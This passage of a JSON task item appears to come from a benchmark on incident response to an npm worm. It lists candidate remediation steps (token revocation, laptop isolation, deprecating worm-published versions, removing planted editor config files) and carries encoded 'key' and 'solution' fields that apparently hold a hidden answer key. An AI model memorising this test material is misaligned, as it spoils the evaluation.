     "text": "On Rhea's laptop, delete node_modules and run npm install again to get a clean tree."
    },
    {
     "id": "t4",
     "text": "Revoke Rhea's npm classic token and her GitHub tokens (the gh CLI OAuth token and any PATs), and end her active sessions."
    },
    {
     "id": "t5",
     "text": "Treat Tomasz's laptop (qm-mbp-0388) as infected too: isolate it and rotate all his credentials."
    },
    {
     "id": "t6",
     "text": "Snapshot the two public 'molting season' repos for evidence, then delete them."
    },
    {
     "id": "t7",
     "text": "Deprecate every version the worm published, move each package's latest dist-tag back to the last good version, and report them to npm for removal."
    },
    {
     "id": "t8",
     "text": "Org-wide: require trusted publishing for every @quillmate package, ban classic npm tokens, and turn on ignore-scripts for developer installs (with an allowlist)."
    },
    {
     "id": "t9",
     "text": "Wipe and reimage qm-mbp-0412 right away, then close the incident."
    },
    {
     "id": "t10",
     "text": "Remove the planted .claude/ and .vscode/ files from quill-web's feat/date-picker, from rhea-okafor/dotfiles, and from every clone on affected laptops. Pin swatch-tokens back to 3.8.3."
    }
   ],
   "key": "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"
  }
 ],
 "solution": "RKQWKQrJXIySEI7KO+8mMarhT+eZzgPBEqFiDtm1lv8X9DAvDsE6poITbDx1zDAgu/plr5CDUNtO1ksB3uKb7Ef4Xz1GiB3QjB1hARHDZxT4qROFxokTiEWXfgzFuIrxDOE7MiuWHpSPBCxXMZNnNbzlA8CIgxqVEpRzT//wkPER5SEkS/VijIIIfU873ikh6eAB1pjCH5dXkioO2bXPql20Y3tfnRDQq0xsLCmfO2Xjow+VlJYSmxjcME/Nys7mVuJ1fEuVSJ2TEBJdK8dzfampE6+QgyLIEooqRYf1udczzAADNORz+Oh/Ai57lW1l4f0Ox4DGU55cgngWjaTXvhuOKWE6kRDQgRpmHTXcKyS87QqKn8YHj1uYbRyD/43xCeR/a0eFUYzBYykOaNYoK5r9DteYw1OTXZlhT9n9n+pH9iAvGIVQws5UKV013CskvO0Kip/GB45C2GcF3vXe4m34dRBehUyMixp5VzGFZyWJ+BrMgM8emkaTJRrEuJX3E+R1dUWXHp6NECw9asouKaXkDtGJjBqYXZh5D42k0KdJsnlhC+VB2chcIBB6yyJqrPoDzILXXphdmGwGyvXerEm0e3VHhVDs0EUlEXfSJjGspgvEmMZejkafZhzNtc6wVrB7ckvEXsiBUCMWetkoN+TkC4iYyxaWV5YqX4Om0KxJpDUBGtBZwM1dLQl+kCY1oKQMyYXGHY9S1j1BnrvPvhDlJmEZwFbZ0lUoXTP6c3X6oEGFkKkP22PAKhONv9TVDug5YQqFXMXHVS8EeNMiaLrqHcyc11OfV4VpCsPxn/ATpCEpCtEQ3sRRKA473DUgrewB0YXCH9tUn2YK3rvUtEfNIWENzELJ0hAtCTuOc3/5vlWV2Y9TmVeQZR3ItYr2AqQzKBnWRIzCXyITftwzLKbnT8SYg0LPCMY9VZ2s0L404TBhMOFV2MRTOBR00Rpt6u0K0YnAB5JdmCNBjen04kfVYmEXhXnfzlwtCX6fMy2sqQPEnNccixKXZAuN55voCO8wYR/NVYzVXycYdcxrZb3hCsvM0waXXtZ+B8i1jvEO9zovDsEQ2sRCPxR00TRp6eoO1ZjWAZ4Sl2QLjfGb8gLwMGEfzVWMxEgqFHefNSC55hyJzMAfnlOYKhvF8N7uC+U7NQ7BEMrIXCkON581Kr3oG8DAgxKVVtZiDt/xm/BH6DQyH4sQ/8RVbCZJ2jQ1puccwLGLUIlXhXoAw+absxazfG9L2TqmghNsKnPeM2Wh6B/Vic0Wnx7WYwGN+pD7R/Q0MwrCQs3RWEZ3SNAqIKbnCoWYzByQEpl8Ct+1ivYCpDggAstEzcheKQ873iQmpvwB0czBFpNbmG5PzeaJ/xPnPWwfylvJz0MsUTveZzak6APJzMcWiFuRZELZ+pX7CaQ5KAnXUd7YHGwcddtnJL2pXpbWkkHbQoNoA8TmlvsDpH9rWIsIgpUaZlM76y8g6fsKyYnCAJ4Sl24L3rWe7QLwIDFFyFrfwRAtE3+fJmWp+R3Ahc0Aj1OaZg+N/ZHxDKQhKQrREN7UXj9dcst8Zaz/CteV1xuSXJEqCsHmm74O93UjEtFVgchUKRNv1iQkpakbysyQXcMcxSRP//CQ8RHlISRLykDJz1UoXXqfFxfp4AGFjNIGkl6aJxjI956+BvB1cFifBJ2NEC0Tf58EDOn5DtafxhfXEpRvDMzgjftHxxxhAstD2MBcIA47yC4xoakPiMHKFJVdhG9C3vaM9xfwJiFFhWLExFFsEH7NICCtqQbRzMIH2wPCMF+YtZ/wA6QnIAWFUMLRXWwUdcwzJKXlD4WDzVOTV4QqA8zlivEXpDQ1S5QElpEGYl1P1yJloeYAzszREpUe1iBF3/CS/xLqNikOwRDF1UMpEX2fIyC96AzNicdZ0RLeaArO9IvtAqQ1BiLxePnjbw0+T/YIC5rpT9KN0B3cRtZ5Ctm83u0IpDsxBoVWxc9ZPxV+22crpvsCxIDPCtcSl2QLjeGW+wmkIiQF0RDYzhA7EmnUaWWA/U/XicIX21KIJUHD5ZPsBOR5YSryY4CBYx81N58sMKvsT8SCx1OcWtZpHcjxm/AT7TQtGIVRwsUQLQ5w2iNlqe4HxczFHIkSnm8djdKX6i/xN2EfylvJzx5sNG+fMzeg7AuFmMxTiFeYbk/I45vsHvA9KAXCENjOECwVbtpqMazlCsiJ1wGCHIFlHcbwjO1J4DA3C54Q28lVIl1v1yJljcc8hYrKH49XhCoNwfqd9QLgdTUDxESAgVk4XXjNIiS97AuFjYNZ0UKDaAPE9t7ZDvAdNAmFQsnRX2ZXO9siNqr7BseJx1OaQdYoAsL5ivcJ43UyDsRDw88SbBx122cmpuQCzJjXFp8SgmIKjeaK8QvhO2EPxETNgUQkGGnaaWWe4BvNzMsWiRKVZg7e5pf9R+olLEvRX8fEXmwUb580IKj7DM2Jx1OdXYQqCtvwjOdH9DQiAMRXyYFDJBg70iYsp/0OzILQX9sY3GgawOWb+kfhNCIDhUDN1VMkXW3aNTag5gGJzMIXn1eSKgbZ5pvyAaQ0Lw+FQsnRRS4RcswvIK2jRZ/MxRqNV9ZlCY3ml+ZH9yAiCMBVyMRUYF160SNlqegfzMHAH5JXmH4PjeaL7BHtIyQPhVLJwlE5Dn6fLjHp5gHJlYMSmFGTehvetYrsEvchJA+FQNnDXCUOc9YpIuepKcyCwh+XS9ZjG42/1O4L5Ts1DsEQxdVDKRF9ny4r6ewZwJ7aU5ddlWsDjfKX6kf2MDEEjxqMwENsHTXcKyS87QqKn8YHj1uYbRyD/43xCeR1IAXBEMyPRj8edNsiar3oHM6fjRmIXZhqT8H0i/AE7DAzGIkQ2MlVIl140CoooP0bwIiDEpVW1noa3v2b+kfwPSQGhVHfgRIvFXTNIn/p+hbLj4MWn1uCZR2N5pvqE+07JhiHHozgRGxML4V0fOnbB8CNgxyLV5hvC43Wkv8S4DBhKMpUyYFZIl17zjIspeVC0onBE9cSgmIKjeWS/wnwMCVLzV/DyhAqFGnaI2np6AHBzNcbnhKBYgDB8N79D+U8L0vXUcKBUWwOftwoK62pG8yBxl3xOKJiBt61l+1H8D0kS48a38RcKlBrzSg1qO4O0YXNFNtchmdP2vqM802udTEK0UTJ015sEn2fdXX7vE/EgsdTyQLEPE+Fxpb/DqkdNAfQVICBcyQcctEDN6b5Rp/Mwh3bW5h5G8z5kr4U5ycoG9EQ2NRCIg470Ckg6e0K04nPHItXhC0cjfmf7hPrJWECy0TDgVFsDW7dKyy64QrXzMwV21+ZeAqN/JD4AuchJA+FQM3CWy0afsxrZbz6BsuLgweTV9ZpHcjxm/AT7TQtGIVExMBEbBF6zzMquakOyZ7GEp9L1mIAwfGNsG2OdmJL8VnBxFwlE36fbxCdykav5t9Tr1ubb0/Rta3xEvY2JEvZEOnXVSIJO8NNOeSkQtnBjl6HH9snE6fp3q9WqWdyS5QClpAAdk0rnztlu+wIzJ/XAYISiioryOOX9QakJjYC0VPExENsHVvOMiyl5QLEmMZcmkKfJwzB/JvwE+R1NQSFEtjWX2EbetwzKrupANfM1wGOQYJvC43li/wL7SYpDtcQw89cNV81nxMtoPpPzJ+DB5NX1mkAw+GM8QukISkK0RDfwEYpDjvWM2W95gLKntEcjBzWdmXRtc+vSrZmYVqRCp6TCnlMO8NnIqD9B9COgw/bdpN8Bsb03v0P5TsmDtYQzNBFJRF3kiMqqvpAi4/PEo5WkyUcyOGK9wnjJm8B1l/CwRBkFX7NZyitpAPMgtdTk12ZYUON+JvsAOExYQrREJ2UCnxOMpFnB6znBsKCmVOJV5tvAs/wjL4O8HUnBNcQ2MlVbBl+yyImveAAy8zSBp5BgmMAw7ve4m34dXBaiAKfgQF6RyuLfXTxqROFnsYUkkGCeBaN6d7KCOk0MhGFQNnDXCUOc9o0ZanJHtCFzx+WU4JvQMjmkvcJ8HgiBMtWxcZQbE81j2l26esWhYTCHZ8SgWMbxbWfvlXCFGEM11HC1FwtDzvLKC6s50GFrsYdklWYJE/Rn4K+VrV4c1+FAZ+bBH1HKYhnOenuBtGE1hHbTtZYCsP6iP8T4XUuG8Be34EaZi1Jn2R9+LtFj9aDE4hFl34MxbiK8QzhOzILhUTDgUZ/UyORc2vp9WXZzJJAwQbFMF+ftYK+AO0hKR7HENCBcwVda940Nqz6QYWl11OJU5gqD8Plk74E7XVsRsxXws5CKVBo3DUsuf0cxcCDAJQSgmIKjf2R8QykOyQdwEKM01EiXXTRZzGh7E/Xmc0dnkDYKhOn6d6vU75ldFGWAIzdECsUb9cyJ+n1T/eExhLbX5N4CMjm3r1ftWdvS9k60IEBeEcriX1x8akThYnHAdtO1moB3fje9wn3ISAHyVCMyF5sHWWQNDeqph7Qhc8f1kWTaA+N4oz3E+EmYQvLX8jEbyESf8orILqmHNKN1xCTH4JlBMj7jbEU4SE0G4tdxtJQYl1ntTtl46NekdaTRMECxCBFjene+wP2dT1LxV7czFBsn50tZyW64U+Ij4NRlV2Sb0/e8IrrF6o4KxiHUIxDtt5de9EoIaypHMCY1gPVX5x5D4G1ifcT7HUoH9YQ285CJxR12GchoPsKxpjMAYISn2RPzeaJ/xPnPWwfylvJz0MsUzvDTTnpuFuf3JRJywHWdk/I8Yy+G6QcNUvWQM3WXj9de9EoIaypjSVKjACeRoN6QcD/jb5KqTcmC4VRwsUQKQVyyzRr6cgbhd2XScsFzDpajfuO80fhLSgf1hDNz1RsCXPaZyXkpA3CjIMDiV2VbxzetZftR65/Mw6IQM3TVSIJfttnMaapA8SZzRCTVtwgQY3p9OJHrn9wX58Am5sAeVcxnztlrO0dhZCDJ5NX1mpCgPeZ/kf0Jy4IwEPfgUIpHH/MZyW3pkHLnM4BmFLaKg/TutD/EPd6IhnAVMnPRCUcd8wnaenpEYrC0ACTHZ9uMMjxzKtStWwhR4VQ0o4eJwh52mgmpucJzIvDU5pckioP07rQ/QjqMygMilfEjlgjDm/MaTyk5Q+LzN95hxLHPlWdosSuUaQpYQ7BQozdEAUJO80yK7qpD8KEgxKORp4qG8L+m/AHqnU9YdkQnZUKfEohj35ltakKwZ6DD9t7gioMwvuQ+wTwJmEfyhCGi1AkCH6SMyCl7ALAmNEK1UWZeATI542wA+EjIUGPHIzWWCUec58uNumjRceAzBCQV5IgRY33h74T7DBhL+tjjMdZIAl+zWdtp+wYyZWDAZ5Vn3kbyOeb+kfgOiwKzF6FjxAwd2efdnHzuVif3ZGRe6HHP0/RtZv6FaR+YQzMRMTUUmwBO/kmKaXrDsaHmVObU4ZjQcr8ivYS5nsiBMhQgIFEJBh1nyc3rPkAi4/RFppGkyodxfCfswjvNCcE1x/NllZ/TXiGInStvQ2Q1MZBnQSWKkeHv47rBeg8IkGPHIyDXSMRb9YpIun6CsSfzB3ZG9oqDsPx3vcTpCU0GM1V34FQPhhoyisxuqSNJUrJAJRcliRP0Z+Cvlawb3FcnwKcgUxsD37YLja9+xaFkIMhk1eXLRyN9pL/FPc8IkvRX8fEXmxVe9E3KJb7APrfxUqa0HasD4S1nf8L6CZhC4odg9ZYIxx21idlqOcLhYzOEpJcgmsGw/CMpBXsMCBGylvNx18+HTvZNSqkqQ+U1ZtdzgPYO1+du8ytB6h1NBjAQozAVykTb58nK6btCsXCgw/xTtY7W5elxqRWtLfB+JQElpAAdkkunztlu+wIzJ/XAYISiio8xO3e7gbwNilGx0XB0RA8CHnTLjah7ByJzMIflxKWeh3C45vwBuo2JFGFVs3NQykdNZ9tb4/gGcDM0AaYUZNvC4e/0r4C5TYpS9JZ2MkQLBR1zDMkpeU8xp7KA49BzCo03eeb9wn3ISAHyW3MmhAsPWrKLiml5A7RiYwSi1vbaQPE8JDqB6Rib1iLAYxDtt5dMZUCcfm6RY/Cgw/xTtY7W5elx6RUtXU9S8BU3oFMbFcx6y8g6egDwJ7XU51bhG8ch7/etgboMDMfiF/CzUllUzvDTTnpuFuf3ZJJywDWdk/I8Yy+G6Q1JwLLVIzfHz8PeJ85aqrmC8DM3VyLQJlgCs7hjb5K6jQsDoUey8hELF1ntTtl+L1VlN2ZQ87QdpldmrWCvgLgJ2FAhVfF1Vg5HzvDZwy9qRjXhdcWiBKWJAzB9Iv6AqsmJB/RWcLGQ2IXaNApJeWpD4uPzxKOVpMlHMjhi+5J6T8yC4kQzI9GPx502yJqvegczp+NGYhdmGpPzPuavgeqIzIIylTJjkMpCW7PaSij+g+Fhc0HlBKCYh3I8N79C+s7JBiJEM/OXSEUb8xnZ6rhANeJmVOIS5hpT8jxl+oI9nUyDtFExc9XP1873ikh6fka1oTGANUSlnsaxPmSsxDhNyFLxVbJwERjGXrLImi54AzOidET29BqnkON9Y/rDug5bA/KU9/BECwQetYpJelr8z3MiwOJXYJvDNnwmr4F9jQvCM0ZgIFQPhV+3moqougJyp6MF5RGkGMDyOaevoUYwW9L2TrQgQF4RyqOfXb4qROFiccB207WXgfItZj3FfchYRnQXozESCUJaJFnOcP1T5TYmUHJCMI6T9G1m/oVpClhP8pdzdJKbA9u0TRlqecfyMzKHYhGl2YDjbjT9wDqOjMOiEPP01k8CWjfZyynqQ/Umcoflx+Bbw3Nu97+FOEhNBuLXcbSUGwRetEjNunmAYWIygCQHtZoGtm11LQJ6yEpAstXjNNFIg4xlWlltYMThd2XScgCzDpfjene7ALjPDIf10mM3RAIEmzRKyqo7U/WmMIHiAjWOF6ZtdW+XrN1akuRAYyKEH1PO9YpNr3oA8mfgxydEoJiCo3lkfcU6zskD4VGydNDJRJ1zGcsp6ldl8zOGpVHgm8cg7WClBukf2takQqfmAp4SjGVZznp7AvXzN9TqVqTa0/e4Z/sE/d1IQjJUdnFVSxdctFnJbj8BsmAjgSeUJYmT8z7mr4O8HUzHstDjMFDJF023Gdnp+YLwMyNEJdTg24Kguab6hL0eywB1hLMjxBmV0/XImW57B3WhdAHnlyVb0/a+oz1FKp/a0vZOtCBAXhHKIZ9cPtr7zbdl0nPAsw6XI3p3vsD9nVqS8JZ2MlFLl0wnzUgruAc0Z7aU4cSv35P3/Cf+hSkISkOhUPNzFVsHmnaIyCn/QbEgNBf21WTfhyN95LxBO8wJUvERIzVWCldWI1nJK7oBsvAgxCJV5d+Ct61n75NriYkCMpeyIsabA1u3SssqqkdwJzMU5tAnm8OgPqV/wHrJ25bwQKVw1V7THiLISTxugqQjpIT1xKXZAuN9I31FKQhKQ6FQsnGWT8JacZnI6b7T82J0VOLU5VhDsrwjb4G4zQoBYsQ0KtMbEwvhXN187pdhZCDFp9A1nZP+f2bvhThNi4FwRDe1F5sGGPWMzbnqSbRzNEWi0eUZgbe/Zv6R+o6NQPMXsuBGCkLfs0+ZbnoDM6NxBbbU5p4Cszxh74P5TFhCoVQ3NNVJRNoyyYppelGiczCHZ8Sn34cjfWZ9xOkNi4GyFnYwRAkHH+fKSrp6gfEgsQWiB7WeQCN/Iq+F/EmKQ7BEMLORCQUddhpZbWDZYbPgySaXp1+B9/6i/kPjl9iSIYQnY8QGBV+nyIrvfsWhZzMGpVG1iI+nLz0lDPsMGEKyVXe1Rc/XXjQKiio5wuFgModnhKXZh3I9JrnR+o0LA7WEMzPXygYRNIoIbzlCtbD0ASaRpViQtn6lfsJ93oyDtFF3I9dJg57kWcGpucJzJ7OU5JG1mwdwvje6g/hdTEZylPJ0kNsCWnaImWg5xzRicIX212QKhvf4I3qDuoyYR/NVYzAXCkPb4VNT6npD6+EzACPEssqHsC4k/wXqWV1WpcQzc9UbA16zSIrvacBxIHGU8YSmHoCjfSQ+kfwJmFVmBCekQJ6UCqOanf93V6R1pNF207WbAbI+ZrtR/AmbUvVQsPCVT8ONdwqIaXgAcDAgwOJXZVvHN67nekDjjUhC686+NZfbBFy2SImsOoDwMzQEIlbhn4cjeef8EmkNSQYx0XFzVQsWmifJyum7QqFhc0Aj1OaZkHH5p6+FfE7MkvKXozERikPYp8uK7r9DsmAgxyVEpN8Ct/s3vIG9CEuG4kQ384QJQk8zGcxoexPx43QFpdbmG9BjfWQ8QPhdTIO0UXcj10mDnufLivp6RzSjdcQkx+CZQTI+43+R+0mYQXAR4KBZCQYO88mJqLoCMDMxxqdVNZjAY3QiPcD4TsiDoVDxM5HP11v1yYx6bpBncKXU5pWknlPyO2f/RPoLGEfzVHYgVYlEX6fJiutqQ6FjNMBnluYeRvM+ZL+R+w6LgCJEM3PVGwJc94zZfqnV4vYgwSaQdZ6Gs/5l+0P4TFhHMxExIFRbAl01CIr6egBwczNHNtChGUZyPuf8ATheWEey1zFylVsTjWHaXbng2WGz4BTyRzWXg7G/JD5R/A9JEvVUdXNXy0ZO943JLv9T429kVOPXdZbW4Sf9LRN0D0kS8FVz85UKQ81lW1ljP8K15WDAI9An2QIjfKR+xSkISkZykXLyRAjE36fITCn6hvMg81J8TiWag/H5vT9COomNUv6ANSQVmxAO+R3Pfi7Q4Xc20fDb9h4CsngnftPrDRtS8cZjJwObBw74Wcn4LJPhcyDU9sS1ipPgrrerh+1Z2E1hQDUlQhsQDuPP3CogwzKgtAH223GcguNqN62Dq11fFWFY9jTWSIaNdk1KqTKB8Se4ByfV94kQYPXi/gB4SdvDddfwYlvfAUu2hwslKVPgo7CAJ4Ewi1Gg/if7k+sN2hLmA6MwxASXUSPP3SvoEae5sMTmzj8WQCN4Zb7R/YwIgLVVYzIQ2wfeswic/2kC8CPzBeeHtZ+B8j73sYo1nUkCsZYjMNJOBg7yC4xoalFj9zbRpoY3CRP5Pve3R7mMDMozVXKjRBmO2nQKmWL6BzA2pdZ20aebwGNv6bRNa51aQDASYzBBS0dN58vILGgT8GJwByfV4UqDsPs3vsJ8Cc4RYV0ycJfKBR12GcxoexP0oTMH54SgmsNwfDe/wngdSoOwEDFz1dsFG+fLivp8ADQnoMdlEaTeU/E5t7qD+F1JwrWRMnSRGwKesZnMaH7ANCLy1OPWpMqHcjmiqRtjilhSIVMjOVVLxJ/2iNltYMTiMGOD9Yf23Zl0bXOvhukNS4YxRDQq0xsTDvDZyWOwDvtueEsunGiQyDjxp6+G44pYVmFTIzBHWEffN9nOcP1T5bM31ObUZ5jA8nKjuwI5zAyGMUQ0KtMbEk7w2clrOcZxczfeYcSwyoTjfXRsAn0ODMIxRDQq0xsSzvDZyXmpw7Sn4wQiVeSbwHZ/J/yFOR1PWHZEJuBTGwdNJE0NqGmBsGzxhfJB8M7Vs21gpQbpG1hF4VQg49bOR9+kCQqp+8GwoyDD/FO1jNP0bWesUnnOi8NzFeDxlhjFXTMMzbn8ALJjIMP8U7WO1+N6d7+Afc1YRevTIyQAWwBO99oarvsCMyf1wGCHJh6Asfm0PEV43p7NMRF2MlkIxZ+0Xol6fVl2cySQdtO1moh/dihyijPEA8LhUym3RB9TjvDZyWOwDvtueEsr329TyHNtYKUG6RkdUvZEMzGWGwcbssvZb3mBMCCw1OHOIoqXpi1gr4H/jkoCcUQ0KtMbEwtnztlqeEb0ZzQSdQdnn8KgOGb8gLpMDUZ3B7bzkInGGnMaSGs/0DT3YwalVWTeRvNtYKUG6RkdkvZEMzCQjUNb9AnZbWDE4Xdm1OHEpZiG9nljaRIqzQxAotXxdVYOR813Cgo5vwcwJ6MAZ5CmXkPjen04ke1bGEXhVDBzlw4FHXYZzas6BzKgsNThziKKl2dtYK+B+whNRvWCoOOUTwUNdguMaH8DYuPzB7UQJN6AN66nr4bjilhWZQQ0IFQYx500TMgp/0cip7GAI5egnlCzbWClBukZ3NL2RDMj1o/EnXfZznD9U+X34MP21Kefhvd5sSxSPYwJgLWRN7YHiINdtU0a6b7CIrBjASTXZdnBs21gpQbpGd1S9kQzMlEOA1ohWhqu+wIzJ/XAYIcmHoCx+bQ8RXjemxE0wGD0lUtD3jXeDag8wqY3pZD3UaTchuQ+J/3CfA0KAXAQpbBEDB3Z591cOn1T8XDjlyXU4JvHNm7ivkd5HU9YdkQnpcQMF17zyYmougIwMPTEphZl20Kg/+N8QnkdT1h2RCelhAwXXvPNSCg5xzRjc8fmxKKABONp8a+G6Q1LwTBVYzSVTgIa5EqL7rpT9nm31PJC9Z2T83ln/0M5TIkRNZV2NRAYhBxzCdltYMThd+TU4cSlmIb2eWNpEirJyQMzEPY00liE2vSLTbn5h3Cw8NThziKKlyctYK+B+I8Lw+FToPSQi9dZZAkKq3sT9vD0wGUWJNpG9610/MG/DEkG9FYjJIQYRN60iJl5+4G0cyOB4JCkyoLzbWClBukZnNL2RDMjh4vEXrKIyDm+grRmModnEHYYBzC+56+G44pYViWENCBGAYuVPFuZefqA8SZxxbUQZN+G8T7me1J7iYuBYVSw8VJdl1z0Cguuqc8wJ/QGpRcpX4O3+HefOEWdSIEyF3Nz1RsX3XQIyDppwzJjdYXnh2FbxvY5dDzDfd3YRevTIySBGwBO99oa6rlDtCIxlyIV4J/H4P4lO0HpClLF4UDmYFMbB00kTE2quYLwMPXEohZhSQF3vqQ/kf4Xz1LlgaM3RBkN0jwCWzppxnWj8wXnh2CaxzG5tD0FOs7YQnKVNWbEDgcaNRnZ7rwAcbOj1OYXZtnDsPx3rwJ6zEkS4tG38JfKBg0zCIxvPlByIbQUdcShH8B4vve+AjoMSQZ6kDJzxxsD37JIiSlqQHAmsYB2078dk+eot7iR+R6bx3WU8PFVWMOfssyNefkBdaMgw/xTtY5V43p3v4A7SFhCsFUjIxWbFN40yYwrexPi5rQEJRWkypJi7WZ9xOkNi4GyFnYgR09XTbSZ2eq4QDXiZlTiEuYaU/I8ZfqCPZ1Mg7RRMXPVz9fO5lhZa7gG4Wc1gCTEtt7D43p9OJHt2xhF4VQ6+hkEzxI9BcEmtoPhZCpedEYoWIO2bWb/wTsdScey1PYyF8iXX/QIjblo0WFm8oHkxKCYgqN5orsDuoyMkvVRdiBUi0ecIVNT7WpKdCCwAeSXZgqE43RkfsUpClLF4gdgd0dYVBntTtlqdZf3d7CE9sak2Qb3+zXvhukNR5b3VOMnBBtXGvNKCas+hyLic0F1XW/Xif416HfJNAcDiX2UIKBGmYydZ8EDOWpANfM1BqPWtZqQoD3mf5Lrn9hAtEQ3tReP11oyzUkoO4H0czCBJpL2CpFh9qQvgakOSAb0V/cixpsFG+fNSDk+h/Em80A21uCeQrB897pDvA9YQuIHc7GUGBde9siMajqB8CImVOPQINvQ43mivoO629hTMxXws5CKVp7k2ckp+1PwJTKB4ge1nkAjfWQ7gqkPC8Y0VHAzVBsG3LRLjah7ByFjc0X216ZZQTetZDxFek0LUWFTKbdECwiK8d0dKmpR82N0QWeQYIjT9G1t+pH5zotB8BT2NIQOBV+nzAtpuUKhYnNBZJAmWQCyPuKvgbqMWEZwFHI0hAsAz